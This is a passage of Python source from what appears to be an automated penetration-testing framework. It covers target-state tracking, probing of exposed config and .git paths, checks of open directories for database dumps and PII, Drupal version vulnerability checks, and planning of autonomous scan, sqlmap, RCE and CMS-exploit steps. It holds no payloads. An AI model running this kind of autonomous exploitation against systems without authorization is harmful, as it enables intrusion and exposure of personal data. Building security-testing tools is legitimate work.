        hosts.add(_normalize_base_url(url))
        known[parsed.path] = sorted(h for h in hosts if h)


def _update_target_state_from_artifacts(domain: str, session_id: str | None = None) -> dict:
    state = _load_target_state(domain)
    recon_dir = _resolve_recon_dir(domain, session_id=session_id)
    findings_dir = _resolve_findings_dir(domain, session_id=session_id)
    state["last_session_id"] = session_id

    waf_hosts = set(state.get("waf_hosts", []))
    live_count = _line_count(os.path.join(recon_dir, "live", "urls.txt"))
    rate_limited = _extract_urls(_read_text(os.path.join(recon_dir, "live", "status_429.txt")))
    for url in rate_limited:
        base = _normalize_base_url(url)
        if base:
            waf_hosts.add(base)
    state["waf_hosts"] = sorted(waf_hosts)

    if live_count > 0 and rate_limited:
        ratio = len(rate_limited) / max(live_count, 1)
        if ratio >= 0.40:
            state["rate_limit_hint"] = 40
        elif ratio >= 0.20:
            state["rate_limit_hint"] = 75

    historical_cves = state.setdefault("historical_cve_hits", {})
    for rel in ("cves/nuclei_cve_confirmed.txt", "cves/nuclei_cves_all.txt"):
        path = os.path.join(findings_dir, rel)
        if not os.path.isfile(path):
            continue
        try:
            lines = open(path, errors="ignore").read().splitlines()
        except OSError:
            continue
        for line in lines:
            urls = _extract_urls(line)
            if not urls:
                continue
            template = ""
            match = re.search(r"\[([A-Za-z0-9._:-]+)\]", line)
            if match:
                template = match.group(1)
            host = urlsplit(urls[0]).netloc
            if not host:
                continue
            entries = set(historical_cves.get(host, []))
            if template:
                entries.add(template)
            historical_cves[host] = sorted(entries)

    for rel in (
        "exposure/config_files.txt",
        "exposure/verified_sensitive.txt",
        "exposure/propagated_config_hits.txt",
    ):
        _update_known_exposed_paths_from_file(state, os.path.join(recon_dir, rel))
        _update_known_exposed_paths_from_file(state, os.path.join(findings_dir, rel))

    _save_target_state(domain, state)
    return state


def _adaptive_runtime_overrides(domain: str) -> dict[str, str]:
    state = _load_target_state(domain)
    rate = state.get("rate_limit_hint")
    if not isinstance(rate, int) or rate <= 0:
        return {}
    threads = 12 if rate <= 50 else 20
    return {
        "RATE_LIMIT_OVERRIDE": str(rate),
        "THREADS_OVERRIDE": str(threads),
    }


def _shell_env_prefix(env_map: dict[str, str]) -> str:
    if not env_map:
        return ""
    return " ".join(f'{key}={shlex.quote(str(value))}' for key, value in env_map.items()) + " "


def _write_exposed_data_pii_findings(results, findings_dir) -> int:
    """v10.6.0 — write CRITICAL/HIGH exposed-data results (open dirs serving DB dumps /
    PII) to findings/exposure/exposed_data_pii.txt so the reporter ingests them as
    T1552 exposure findings. Low/info are skipped. Returns how many were written."""
    lines = []
    for r in results or []:
        if r.get("severity") not in ("critical", "high"):
            continue
        parts = [f"[{r['severity'].upper()}] {r.get('url', '')}"]
        if r.get("backups"):
            parts.append("downloadable DB/data: " + ", ".join(list(r["backups"])[:10]))
        if r.get("pii_indicators"):
            inds = sorted({h.get("indicator", "") for h in r["pii_indicators"] if h.get("indicator")})
            if inds:
                parts.append("PII indicators: " + ", ".join(inds))
        lines.append(" — ".join(parts))
    out = os.path.join(findings_dir, "exposure", "exposed_data_pii.txt")
    if not lines:
        try:
            os.unlink(out)
        except OSError:
            pass
        return 0
    os.makedirs(os.path.dirname(out), exist_ok=True)
    try:
        import storage
        storage.atomic_write_text(out, "\n".join(lines) + "\n", mode=0o600)
    except Exception:
        with open(out, "w") as fh:
            fh.write("\n".join(lines) + "\n")
    return len(lines)


def _scan_exposed_data_pii(domain: str, session_id: str | None = None) -> int:
    """v10.6.0 — fetch recon-flagged exposed dirs (exposure/config_files.txt) and check
    them for downloadable DB dumps / PII; write CRITICAL/HIGH findings. No-op when the
    module or the exposed-dir list is absent. Closes the gap where the tool flagged an
    exposed /db/ path but never looked inside it for actual PII."""
    try:
        import exposed_data_pii
    except Exception:
        return 0
    recon_dir = _resolve_recon_dir(domain, session_id=session_id)
    cfg = os.path.join(recon_dir, "exposure", "config_files.txt")
    if not os.path.isfile(cfg):
        return 0
    urls: set = set()
    try:
        for ln in open(cfg, errors="ignore"):
            urls.update(re.findall(r"https?://[^\s'\"]+", ln))
    except OSError:
        return 0
    if not urls:
        return 0
    try:
        results = exposed_data_pii.run(sorted(urls))
    except Exception:
        return 0
    findings_dir = _resolve_findings_dir(domain, session_id=session_id, create=True)
    n = _write_exposed_data_pii_findings(results, findings_dir)
    if n:
        log("crit", f"Exposed-data PII: {n} open dir(s) serving DB dumps / PII "
                    f"→ findings/exposure/exposed_data_pii.txt")
    return n


_GIT_SIG_RE = re.compile(r"type=(git-head-sig|git-config-sig)\b")
_URL_IN_LINE_RE = re.compile(r"https?://[^\s'\"]+")


def _promote_git_exposure_findings(domain: str, session_id: str | None = None) -> int:
    """v10.7.1 — promote recon-layer .git body-signature detections into the findings
    pipeline. recon.sh Phase 9 writes git-head-sig / git-config-sig hits to
    exposure/config_files.txt (recon artifacts only), so a confirmed .git exposure
    never reached findings/ or the VAPT report (2026-12-08 run-5: real exposure,
    report shipped 10 email-posture findings and missed it). One line per host
    (http/https variants collapse; https preferred) is written to
    findings/exposure/git_exposure.txt, which reporter.py ingests via the exposure/
    SUBDIR_VTYPE mapping (T1552). Rebuilt atomically each run → idempotent on resume."""
    recon_dir = _resolve_recon_dir(domain, session_id=session_id)
    cfg = os.path.join(recon_dir, "exposure", "config_files.txt")
    if not os.path.isfile(cfg):
        return 0
    # host -> {"head": (url, branch), "config": (url, remote)}
    per_host: dict[str, dict[str, tuple[str, str]]] = {}
    try:
        lines = open(cfg, errors="ignore").read().splitlines()
    except OSError:
        return 0
    for ln in lines:
        sig = _GIT_SIG_RE.search(ln)
        if not sig:
            continue
        um = _URL_IN_LINE_RE.search(ln)
        if not um:
            continue
        url = um.group(0)
        parsed = urlsplit(url)
        host = parsed.netloc.lower()
        if not host:
            continue
        path = parsed.path
        kind = "head" if path.rstrip("/").endswith("HEAD") else "config"
        detail = ""
        sm = re.search(r"snippet=(.*)$", ln)
        if sm:
            detail = sm.group(1).strip()
        existing = per_host.setdefault(host, {}).get(kind)
        # Prefer https evidence URLs; keep the first of equal scheme.
        if existing is None or (url.startswith("https://") and not existing[0].startswith("https://")):
            per_host[host][kind] = (url, detail)
    if not per_host:
        return 0

    out_lines = []
    for host in sorted(per_host):
        parts = []
        head = per_host[host].get("head")
        if head:
            branch = head[1].replace("ref:", "").strip() or "unknown"
            parts.append(f".git/HEAD readable (branch: {branch})")
        config = per_host[host].get("config")
        if config:
            remote = ""
            rm = re.search(r"url\s*=\s*(\S+)", config[1])
            if rm:
                remote = rm.group(1).rstrip(",;")
                # recon.sh caps the persisted snippet at 180 chars, so the remote
                # URL is often cut mid-token — mark it instead of shipping a
                # truncated-looking URL.
                if len(config[1]) >= 175:
                    remote += "…"
            parts.append(f".git/config readable (remote: {remote})" if remote
                         else ".git/config readable")
        evidence = head[0] if head else (config[0] if config else f"https://{host}")
        out_lines.append("[HIGH] " + evidence + " — exposed git repository: "
                         + "; ".join(parts)
                         + " — full source history downloadable (git-dumper), "
                           "remote URL and credentials may leak")
    findings_dir = _resolve_findings_dir(domain, session_id=session_id, create=True)
    out = os.path.join(findings_dir, "exposure", "git_exposure.txt")
    os.makedirs(os.path.dirname(out), exist_ok=True)
    try:
        import storage
        storage.atomic_write_text(out, "\n".join(out_lines) + "\n", mode=0o600)
    except Exception:
        with open(out, "w") as fh:
            fh.write("\n".join(out_lines) + "\n")
    return len(out_lines)


def _propagate_exposed_paths(domain: str, session_id: str | None = None, limit_paths: int = 20, max_workers: int = 12) -> int:
    recon_dir = _resolve_recon_dir(domain, session_id=session_id)
    findings_dir = _resolve_findings_dir(domain, session_id=session_id, create=True)
    live_file = os.path.join(recon_dir, "live", "urls.txt")
    if not os.path.isfile(live_file):
        return 0

    live_hosts: list[str] = []
    seen_hosts: set[str] = set()
    try:
        for raw in open(live_file, errors="ignore"):
            base = _normalize_base_url(raw.strip())
            if base and base not in seen_hosts:
                seen_hosts.add(base)
                live_hosts.append(base)
    except OSError:
        return 0
    if not live_hosts:
        return 0

    source_paths: dict[str, set[str]] = {}
    for rel in (
        ("recon", "exposure/config_files.txt"),
        ("findings", "exposure/verified_sensitive.txt"),
        ("findings", "exposure/config_files.txt"),
    ):
        base_dir = recon_dir if rel[0] == "recon" else findings_dir
        path = os.path.join(base_dir, rel[1])
        if not os.path.isfile(path):
            continue
        try:
            content = open(path, errors="ignore").read()
        except OSError:
            continue
        for url in _extract_urls(content):
            parsed = urlsplit(url)
            if not parsed.path or parsed.path == "/":
                continue
            if not _propagatable_exposed_path(parsed.path):
                continue
            source_paths.setdefault(parsed.path, set()).add(_normalize_base_url(url))

    if not source_paths:
        return 0

    ranked_paths = sorted(
        source_paths.items(),
        key=lambda item: (-len(item[1]), item[0]),
    )[:max(1, limit_paths)]

    out_dir = os.path.join(findings_dir, "exposure")
    os.makedirs(out_dir, exist_ok=True)
    out_file = os.path.join(out_dir, "propagated_config_hits.txt")
    existing = set()
    if os.path.isfile(out_file):
        try:
            existing = {line.strip() for line in open(out_file, errors="ignore") if line.strip()}
        except OSError:
            existing = set()

    tasks: list[tuple[str, str, str, str]] = []
    for path_value, source_bases in ranked_paths:
        sources = ",".join(sorted(source_bases)[:3])
        for base in live_hosts:
            if base in source_bases:
                continue
            tasks.append((path_value, base, f"{base.rstrip('/')}{path_value}", sources))

    def worker(item: tuple[str, str, str, str]) -> str | None:
        path_value, _base, url, sources = item
        status, content_type = _probe_url_headers(url)
        if status == 200 and _looks_textual_content_type(content_type):
            if _propagated_soft404(path_value, content_type):
                return None   # SPA/CDN soft-404: index.html served for a config path, not the file
            return f"[PROPAGATED] path={path_value} url={url} sources={sources}"
        # Magika deep-classify: detect exposed executables/webshells
        if status == 200:
            magika_hit = _classify_exposed_file(url, domain, session_id=session_id)
            if magika_hit:
                return magika_hit
        return None

    hits: list[str] = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as pool:
        for output in pool.map(worker, tasks):
            if output and output not in existing:
                existing.add(output)
                hits.append(output)

    if hits:
        with open(out_file, "a") as fh:
            for line in hits:
                fh.write(line + "\n")
        state = _load_target_state(domain)
        known = state.setdefault("known_exposed_paths", {})
        for line in hits:
            urls = _extract_urls(line)
            if not urls:
                continue
            parsed = urlsplit(urls[0])
            if not parsed.path:
                continue
            hosts = set(known.get(parsed.path, []))
            hosts.add(_normalize_base_url(urls[0]))
            known[parsed.path] = sorted(h for h in hosts if h)
        _save_target_state(domain, state)
    return len(hits)


def _version_tuple(version: str) -> tuple[int, ...]:
    parts = []
    for chunk in str(version).split("."):
        if not chunk.isdigit():
            break
        parts.append(int(chunk))
    return tuple(parts)


def _is_vulnerable_drupal_version(version: str) -> bool:
    parts = _version_tuple(version)
    if not parts:
        return False
    if parts[0] == 7:
        return parts < (7, 58)
    if parts[0] == 8:
        return (
            parts < (8, 3, 9)
            or ((8, 4, 0) <= parts < (8, 4, 6))
            or ((8, 5, 0) <= parts < (8, 5, 1))
        )
    return False


def _recon_domain_root(domain: str) -> str:
    return os.path.join(RECON_DIR, domain)


def _findings_domain_root(domain: str) -> str:
    return os.path.join(FINDINGS_DIR, domain)


def _reports_domain_root(domain: str) -> str:
    return os.path.join(REPORTS_DIR, domain)


def _recon_sessions_root(domain: str) -> str:
    return os.path.join(_recon_domain_root(domain), "sessions")


def _findings_sessions_root(domain: str) -> str:
    return os.path.join(_findings_domain_root(domain), "sessions")


def _reports_sessions_root(domain: str) -> str:
    return os.path.join(_reports_domain_root(domain), "sessions")


def _recon_session_dir(domain: str, session_id: str) -> str:
    return os.path.join(_recon_sessions_root(domain), session_id)


def _findings_session_dir(domain: str, session_id: str) -> str:
    return os.path.join(_findings_sessions_root(domain), session_id)


def _reports_session_dir(domain: str, session_id: str) -> str:
    return os.path.join(_reports_sessions_root(domain), session_id)


def _recon_active_meta_path(domain: str) -> str:
    return os.path.join(_recon_domain_root(domain), "active_session.json")


def _recon_active_link(domain: str) -> str:
    return os.path.join(_recon_domain_root(domain), "active")


def _runtime_session_id(domain: str) -> str | None:
    return _RUNTIME_SESSION_IDS.get(domain)


def _remember_runtime_session(domain: str, session_id: str | None) -> None:
    _RUNTIME_SESSION_IDS[domain] = session_id


def _generate_session_id() -> str:
    return f"{datetime.now().strftime('%Y%m%d_%H%M%S')}_{os.urandom(2).hex()}"


def _legacy_recon_exists(domain: str) -> bool:
    domain_root = _recon_domain_root(domain)
    if not os.path.isdir(domain_root):
        return False
    for name in ("subdomains", "live", "ports", "urls", "js", "params", "priority", "api_specs"):
        if os.path.exists(os.path.join(domain_root, name)):
            return True
    return False


def _list_recon_sessions(domain: str) -> list[str]:
    sessions_root = _recon_sessions_root(domain)
    if not os.path.isdir(sessions_root):
        return []
    sessions = [
        name for name in os.listdir(sessions_root)
        if os.path.isdir(os.path.join(sessions_root, name))
    ]
    return sorted(sessions)


def _active_recon_session_id(domain: str) -> str | None:
    runtime_session_id = _runtime_session_id(domain)
    if runtime_session_id and os.path.isdir(_recon_session_dir(domain, runtime_session_id)):
        return runtime_session_id
    meta = _load_json(_recon_active_meta_path(domain), {})
    session_id = meta.get("session_id") if isinstance(meta, dict) else None
    if session_id and os.path.isdir(_recon_session_dir(domain, session_id)):
        return session_id
    sessions = _list_recon_sessions(domain)
    return sessions[-1] if sessions else None


def _set_active_recon_session(domain: str, session_id: str) -> str:
    domain_root = _recon_domain_root(domain)
    sessions_root = _recon_sessions_root(domain)
    session_dir = _recon_session_dir(domain, session_id)
    os.makedirs(sessions_root, exist_ok=True)
    os.makedirs(session_dir, exist_ok=True)

    active_link = _recon_active_link(domain)
    try:
        if os.path.lexists(active_link):
            os.unlink(active_link)
        rel_target = os.path.relpath(session_dir, domain_root)
        os.symlink(rel_target, active_link)
    except OSError:
        pass

    _write_json(_recon_active_meta_path(domain), {
        "target": domain,
        "session_id": session_id,
        "recon_dir": session_dir,
        "updated_at": datetime.now().isoformat(timespec="seconds"),
    })
    _remember_runtime_session(domain, session_id)
    _bind_session_tool_cache(domain, session_dir)
    return session_dir


def _activate_recon_session(
    domain: str,
    requested_session_id: str | None = None,
    create: bool = False,
) -> tuple[str | None, str]:
    if create:
        session_id = requested_session_id or _generate_session_id()
        session_dir = _set_active_recon_session(domain, session_id)
        return session_id, session_dir

    session_id = requested_session_id
    explicit_session = session_id not in (None, "", "latest")
    if session_id in (None, "", "latest"):
        session_id = _active_recon_session_id(domain)
    if session_id:
        session_dir = _recon_session_dir(domain, session_id)
        if os.path.isdir(session_dir):
            _remember_runtime_session(domain, session_id)
            _bind_session_tool_cache(domain, session_dir)
            return session_id, session_dir
    if explicit_session:
        return None, ""
    if _legacy_recon_exists(domain):
        _remember_runtime_session(domain, None)
        return None, _recon_domain_root(domain)
    return None, ""


def _resolve_recon_dir(domain: str, session_id: str | None = None) -> str:
    _, recon_dir = _activate_recon_session(domain, requested_session_id=session_id, create=False)
    return recon_dir or _recon_domain_root(domain)


def _resolve_findings_dir(domain: str, session_id: str | None = None, create: bool = False) -> str:
    active_session_id = session_id if session_id not in (None, "", "latest") else (_runtime_session_id(domain) or _active_recon_session_id(domain))
    if active_session_id:
        findings_dir = _findings_session_dir(domain, active_session_id)
    else:
        findings_dir = _findings_domain_root(domain)
    if create:
        os.makedirs(findings_dir, exist_ok=True)
        global _LAST_FINDINGS_DIR
        _LAST_FINDINGS_DIR = findings_dir   # remember for the interrupt coverage-flush
    return findings_dir


def _resolve_reports_dir(domain: str, session_id: str | None = None, create: bool = False) -> str:
    active_session_id = session_id if session_id not in (None, "", "latest") else (_runtime_session_id(domain) or _active_recon_session_id(domain))
    if active_session_id:
        report_dir = _reports_session_dir(domain, active_session_id)
    else:
        report_dir = _reports_domain_root(domain)
    if create:
        os.makedirs(report_dir, exist_ok=True)
    return report_dir


def _autonomous_session_path(domain: str, session_id: str | None = None) -> str:
    if session_id:
        return os.path.join(TARGETS_DIR, domain, "sessions", session_id, "autonomous_session.json")
    return os.path.join(TARGETS_DIR, domain, "autonomous_session.json")


def _collect_completed_steps(domain: str, session_id: str | None = None) -> set[str]:
    recon_dir = _resolve_recon_dir(domain, session_id=session_id)
    findings_dir = _resolve_findings_dir(domain, session_id=session_id)
    completed = set()

    # audit-fix: live/httpx_full.txt is written incrementally during recon, so a
    # recon that was SIGKILLed by the watchdog / hit the wall-clock timeout would
    # otherwise be treated as fully completed and never re-run on resume. The
    # subprocess timeout path drops a .recon_truncated marker in the recon dir;
    # gate the completion on its absence so a truncated recon is re-run.
    recon_manifest = _manifest_phase_completed(findings_dir, "RECON")
    recon_artifact = (
        _file_nonempty(os.path.join(recon_dir, "live", "httpx_full.txt"))
        and not os.path.exists(os.path.join(recon_dir, ".recon_truncated"))
    )
    if recon_manifest is True or (recon_manifest is None and recon_artifact):
        completed.add("recon")
    if any(_file_nonempty(os.path.join(recon_dir, "js", name)) for name in (
        "endpoints.txt", "js_urls.txt", "jsluice_endpoints.txt",
    )):
        completed.add("js_analysis")
    if any(_file_nonempty(os.path.join(recon_dir, "secrets", name)) for name in (
        "trufflehog_recon.json", "githound.txt",
    )):
        completed.add("secret_hunt")
    if any(_file_nonempty(os.path.join(recon_dir, "params", name)) for name in (
        "arjun.json", "paramspider.txt",
    )):
        completed.add("param_discovery")
    if any(_file_nonempty(os.path.join(recon_dir, "api", name)) for name in (
        "kiterunner.txt", "feroxbuster.json",
    )):
        completed.add("api_fuzz")
    if _file_nonempty(os.path.join(recon_dir, "cors", "cors_findings.txt")):
        completed.add("cors")
    scan_manifest = _manifest_phase_completed(findings_dir, "VULN SCAN")
    scan_artifact = any(_file_nonempty(os.path.join(findings_dir, name)) for name in (
        "summary.txt", "nuclei_findings.txt", "nuclei_full.txt",
    ))
    if scan_manifest is True or (scan_manifest is None and scan_artifact):
        completed.add("scan")
    if _phase_or_legacy_artifact(
        findings_dir, ("CMS EXPLOIT",), os.path.join(findings_dir, "cms")
    ):
        completed.add("cms_exploit")
    if _phase_or_legacy_artifact(
        findings_dir, ("RCE SCAN",), os.path.join(findings_dir, "rce")
    ):
        completed.add("rce_scan")
    if _phase_or_legacy_artifact(
        findings_dir, ("SQLMAP",), os.path.join(findings_dir, "sqlmap")
    ):
        completed.add("sqlmap")
    if _phase_or_legacy_artifact(
        findings_dir, ("JWT AUDIT",), os.path.join(findings_dir, "jwt")
    ):
        completed.add("jwt_audit")
    if _phase_or_legacy_artifact(
        findings_dir, ("CVE HUNT",), os.path.join(findings_dir, "cves")
    ):
        completed.add("cve_hunt")
    if _file_nonempty(os.path.join(findings_dir, "zero_day", "zero_day_findings.json")):
        completed.add("zero_day")
    if any(os.path.exists(os.path.join(recon_dir, name)) for name in (
            "ports/.nmap.failed", "urls/.urls.failed")):
        completed.discard("recon")
    completed.difference_update(_api_pending_consumers(domain, session_id=session_id))
    return completed


def _load_autonomous_session(
    domain: str,
    quick: bool = False,
    allow_destructive: bool = False,
    max_steps: int = DEFAULT_AUTONOMOUS_STEPS,
    resume: bool = False,
    session_id: str | None = None,
) -> dict:
    session_file = _autonomous_session_path(domain, session_id=session_id)
    default = {
        "target": domain,
        "mode": "autonomous",
        "created_at": datetime.now().isoformat(timespec="seconds"),
        "updated_at": datetime.now().isoformat(timespec="seconds"),
        "quick": quick,
        "allow_destructive": allow_destructive,
        "max_steps": max_steps,
        "completed_steps": [],
        "attempted_steps": [],
        "last_plan": [],
        "signals": {},
        "last_result": {},
        "brain_next_action": "",
        "session_file": session_file,
        "resume": resume,
        "session_id": session_id,
    }
    session = _load_json(session_file, default) if resume else dict(default)
    if not isinstance(session, dict):
        session = default
    session.setdefault("target", domain)
    session.setdefault("mode", "autonomous")
    session.setdefault("created_at", default["created_at"])
    session.setdefault("completed_steps", [])
    session.setdefault("attempted_steps", [])
    session.setdefault("last_plan", [])
    session.setdefault("signals", {})
    session.setdefault("last_result", {})
    session.setdefault("brain_next_action", "")
    session.setdefault("session_id", session_id)
    session["quick"] = quick
    session["allow_destructive"] = allow_destructive
    session["max_steps"] = max_steps
    session["session_file"] = session_file
    session["resume"] = resume

    if resume:
        current_completed = sorted(
            set(session.get("completed_steps", []))
            | _collect_completed_steps(domain, session_id=session_id)
        )
    else:
        current_completed = []
        if _file_nonempty(os.path.join(_resolve_recon_dir(domain, session_id=session_id), "live", "httpx_full.txt")):
            current_completed.append("recon")
    pending = _api_pending_consumers(domain, session_id=session_id)
    if any(os.path.exists(os.path.join(_resolve_recon_dir(domain, session_id=session_id), name))
           for name in ("ports/.nmap.failed", "urls/.urls.failed")):
        pending.add("recon")
    session["completed_steps"] = sorted(set(current_completed) - pending)
    return session


def _save_autonomous_session(session: dict) -> None:
    session["updated_at"] = datetime.now().isoformat(timespec="seconds")
    session_file = session.get("session_file") or _autonomous_session_path(
        session["target"],
        session_id=session.get("session_id"),
    )
    _write_json(session_file, session)


def _collect_autonomous_signals(domain: str) -> dict:
    recon_dir = _resolve_recon_dir(domain)
    findings_dir = _resolve_findings_dir(domain)
    target_state = _load_target_state(domain)
    attack_surface = _load_json(
        os.path.join(recon_dir, "priority", "attack_surface.json"),
        {},
    )
    tech_clusters = [
        item.get("tech", "")
        for item in attack_surface.get("tech_clusters", [])
        if item.get("tech")
    ]
    checks = [
        item.get("check", "")
        for item in attack_surface.get("priority_recommendations", [])
        if item.get("check")
    ]
    version_hints = [
        item.get("version", "")
        for item in attack_surface.get("detected_versions", [])
        if item.get("version")
    ]

    signals = {
        "recon_exists": _file_nonempty(os.path.join(recon_dir, "live", "httpx_full.txt")),
        "live_hosts": _line_count(os.path.join(recon_dir, "live", "urls.txt")),
        "critical_hosts": _line_count(os.path.join(recon_dir, "priority", "critical_hosts.txt")),
        "high_hosts": _line_count(os.path.join(recon_dir, "priority", "high_hosts.txt")),
        "parameterized_urls": _line_count(os.path.join(recon_dir, "urls", "with_params.txt")),
        "api_endpoints": _line_count(os.path.join(recon_dir, "urls", "api_endpoints.txt")),
        "openapi_specs": _line_count(os.path.join(recon_dir, "api_specs", "spec_urls.txt")),
        "openapi_public_ops": _line_count(os.path.join(recon_dir, "api_specs", "public_operations.txt")),
        "openapi_unauth_findings": _line_count(os.path.join(recon_dir, "api_specs", "unauth_api_findings.txt")),
        "graphql_endpoints": _line_count(os.path.join(recon_dir, "urls", "graphql.txt")),
        "js_files": _line_count(os.path.join(recon_dir, "urls", "js_files.txt")),
        "status_401": _line_count(os.path.join(recon_dir, "live", "status_401.txt")),
        "status_403": _line_count(os.path.join(recon_dir, "live", "status_403.txt")),
        "status_429": _line_count(os.path.join(recon_dir, "live", "status_429.txt")),
        "idor_candidates": _line_count(os.path.join(findings_dir, "idor", "idor_candidates.txt")),
        "api_sequential_ids": _line_count(os.path.join(findings_dir, "idor", "api_sequential_ids.txt")),
        "unauth_api_hits": _line_count(os.path.join(findings_dir, "auth_bypass", "unauth_api_access.txt")),
        "bypass_hits": _line_count(os.path.join(findings_dir, "auth_bypass", "403_bypass_hits.txt")),
        "sqli_hits": (
            _line_count(os.path.join(findings_dir, "sqli", "nuclei_sqli.txt")) +
            _line_count(os.path.join(findings_dir, "sqlmap", "sqlmap_results.txt")) +
            _line_count(os.path.join(findings_dir, "sqli", "sqlmap_confirmed.txt"))
        ),
        "verified_sensitive": (
            _line_count(os.path.join(findings_dir, "exposure", "verified_sensitive.txt")) +
            _line_count(os.path.join(recon_dir, "exposure", "config_files.txt"))
        ),
        "propagated_exposure_hits": _line_count(os.path.join(findings_dir, "exposure", "propagated_config_hits.txt")),
        "upload_candidates": _line_count(os.path.join(findings_dir, "upload", "upload_candidates.tsv")),
        "confirmed_cves": _line_count(os.path.join(findings_dir, "cves", "nuclei_cve_confirmed.txt")),
        "tech_clusters": tech_clusters,
        "priority_checks": checks,
        "version_hints": version_hints,
        "known_waf_hosts": len(target_state.get("waf_hosts", [])),
        "known_report_hashes": len(target_state.get("reported_finding_hashes", [])),
        "known_exposed_paths": len(target_state.get("known_exposed_paths", {})),
    }

    for version_hint in version_hints:
        lower = version_hint.lower()
        if lower.startswith("drupal "):
            tech_clusters.append("drupal")
        elif lower.startswith("php "):
            tech_clusters.append("php")

    tech_set = {tech.lower() for tech in tech_clusters}
    signals["ai_surface"] = sorted(tech_set & AUTONOMOUS_AI_TECHS)
    signals["cms_surface"] = sorted(tech_set & AUTONOMOUS_CMS_TECHS)
    signals["rce_surface"] = sorted(tech_set & AUTONOMOUS_RCE_TECHS)
    legacy_drupal_versions = []
    legacy_php_versions = []
    for version_hint in version_hints:
        lower = version_hint.lower()
        if lower.startswith("drupal "):
            version = lower.split(" ", 1)[1].strip()
            parts = _version_tuple(version)
            if parts and parts[0] == 7 and parts < (7, 58):
                legacy_drupal_versions.append(version)
        elif lower.startswith("php "):
            version = lower.split(" ", 1)[1].strip()
            parts = _version_tuple(version)
            if parts and parts < (7, 0):
                legacy_php_versions.append(version)
    signals["legacy_drupal_versions"] = sorted(set(legacy_drupal_versions))
    signals["legacy_php_versions"] = sorted(set(legacy_php_versions))
    signals["auth_surface"] = (
        signals["status_401"] > 0
        or signals["status_403"] > 0
        or signals["unauth_api_hits"] > 0
        or signals["bypass_hits"] > 0
        or bool(tech_set & AUTONOMOUS_AUTH_TECHS)
    )
    return signals


def _log_best_validation_targets(recon_dir: str, limit: int = 10) -> None:
    attack_surface = _load_json(os.path.join(recon_dir, "priority", "attack_surface.json"), {})
    targets = attack_surface.get("validation_targets", []) or []
    if not targets:
        return
    log("info", "Best validation targets:")
    for item in targets[:limit]:
        url = item.get("url", "").strip()
        if not url:
            continue
        priority = item.get("priority", "MEDIUM")
        confidence = item.get("confidence", "banner")
        detail = ""
        versions = item.get("version_hints", []) or []
        evidence = item.get("evidence_hints", []) or []
        if versions:
            detail = ", ".join(versions[:2])
        elif evidence:
            detail = ", ".join(ev.replace("evidence:", "") for ev in evidence[:2])
        else:
            cves = item.get("cves", []) or []
            if cves:
                detail = cves[0]
        suffix = f" :: {detail}" if detail else ""
        log("info", f"  - {url} [{priority.lower()}/{confidence}]{suffix}")


def _build_autonomous_plan(
    domain: str,
    quick: bool = False,
    allow_destructive: bool = False,
    max_steps: int = DEFAULT_AUTONOMOUS_STEPS,
    completed_steps: set[str] | None = None,
) -> tuple[dict, list[dict]]:
    completed_steps = completed_steps or set()
    signals = _collect_autonomous_signals(domain)
    pending_discovery = _api_pending_consumers(domain)
    plan = []
    planned_steps = set()

    def add(step: str, reason: str, destructive: bool = False) -> None:
        if step in completed_steps or step in planned_steps:
            return
        if destructive and not allow_destructive:
            return
        priority = AUTONOMOUS_STEP_BASE_PRIORITY.get(step, 10)
        if step in pending_discovery:
            priority += 30
        if signals["critical_hosts"] > 0 and step in {"cve_hunt", "rce_scan", "cms_exploit", "api_fuzz", "scan"}:
            priority += 20
        if signals["legacy_drupal_versions"] and step in {"cms_exploit", "cve_hunt"}:
            priority += 30
        if signals["legacy_php_versions"] and step in {"cve_hunt", "scan"}:
            priority += 12
        if signals["openapi_unauth_findings"] > 0 and step in {"api_fuzz", "scan"}:
            priority += 18
        if signals["idor_candidates"] > 0 and step in {"api_fuzz", "scan"}:
            priority += 24
        if signals["api_sequential_ids"] > 0 and step == "api_fuzz":
            priority += 16
        if signals["unauth_api_hits"] > 0 and step in {"api_fuzz", "scan"}:
            priority += 22
        if signals["bypass_hits"] > 0 and step in {"scan", "cors", "jwt_audit"}:
            priority += 10
        if signals["sqli_hits"] > 0 and step == "sqlmap":
            priority += 30
        if signals["verified_sensitive"] > 0 and step in {"scan", "cve_hunt"}:
            priority += 10
        if signals["propagated_exposure_hits"] > 0 and step in {"scan", "cve_hunt"}:
            priority += 18
        if signals["upload_candidates"] > 0 and step == "scan":
            priority += 12
        if signals["confirmed_cves"] > 0 and step == "cve_hunt":
            priority += 14
        if signals["rce_surface"] and step == "rce_scan":
            priority += 18
        if signals["cms_surface"] and step == "cms_exploit":
            priority += 16
        if signals["parameterized_urls"] > 0 and step == "sqlmap":
            priority += 10
        if signals["high_hosts"] > 0 and step == "cve_hunt":
            priority += 8
        plan.append({
            "step": step,
            "reason": reason,
            "destructive": destructive,
            "priority": priority,
        })
        planned_steps.add(step)

    if not signals["recon_exists"]:
        add("recon", "No recon data exists yet, so autonomy starts by building the target map.")
        return signals, plan[:1]

    add("scan", "Run the core vulnerability scan against the prioritized attack surface.")
    for pending_step in sorted(pending_discovery):
        add(pending_step, "Consume new scoped discovery inputs before trusting prior completion.")

    if signals["js_files"] > 0 or signals["ai_surface"]:
        add("js_analysis", f"Client-side or agent UI surface detected ({signals['js_files']} JS files).")
        add("secret_hunt", "Automation platforms and frontends often leak tokens, keys, or webhook secrets.")

    if signals["parameterized_urls"] > 0:
        add("param_discovery", f"{signals['parameterized_urls']} parameterized URLs were already observed.")

    if signals["idor_candidates"] > 0:
        add("api_fuzz", f"IDOR candidates already surfaced ({signals['idor_candidates']}) — expand sibling resource testing.")
    elif signals["unauth_api_hits"] > 0:
        add("api_fuzz", f"Confirmed unauthenticated API responses ({signals['unauth_api_hits']}) — propagate across sibling endpoints.")
    elif signals["openapi_unauth_findings"] > 0:
        add("api_fuzz", f"OpenAPI audit already found {signals['openapi_unauth_findings']} unauthenticated responses worth drilling into.")
    elif signals["openapi_specs"] > 0:
        add("api_fuzz", f"Discovered {signals['openapi_specs']} OpenAPI / Swagger specs with {signals['openapi_public_ops']} public operations.")
    elif signals["api_endpoints"] > 0 or signals["graphql_endpoints"] > 0 or signals["ai_surface"]:
        add("api_fuzz", "API, GraphQL, or agent execution endpoints were discovered.")

    if signals["auth_surface"]:
        add("cors", "Protected endpoints and auth gates are good CORS and proxy-bypass candidates.")
        add("jwt_audit", "The recon surface suggests tokens or auth workflows worth auditing.")

    if (
        signals["critical_hosts"] > 0
        or signals["high_hosts"] > 0
        or signals["ai_surface"]
        or signals["legacy_drupal_versions"]
        or signals["legacy_php_versions"]
    ):
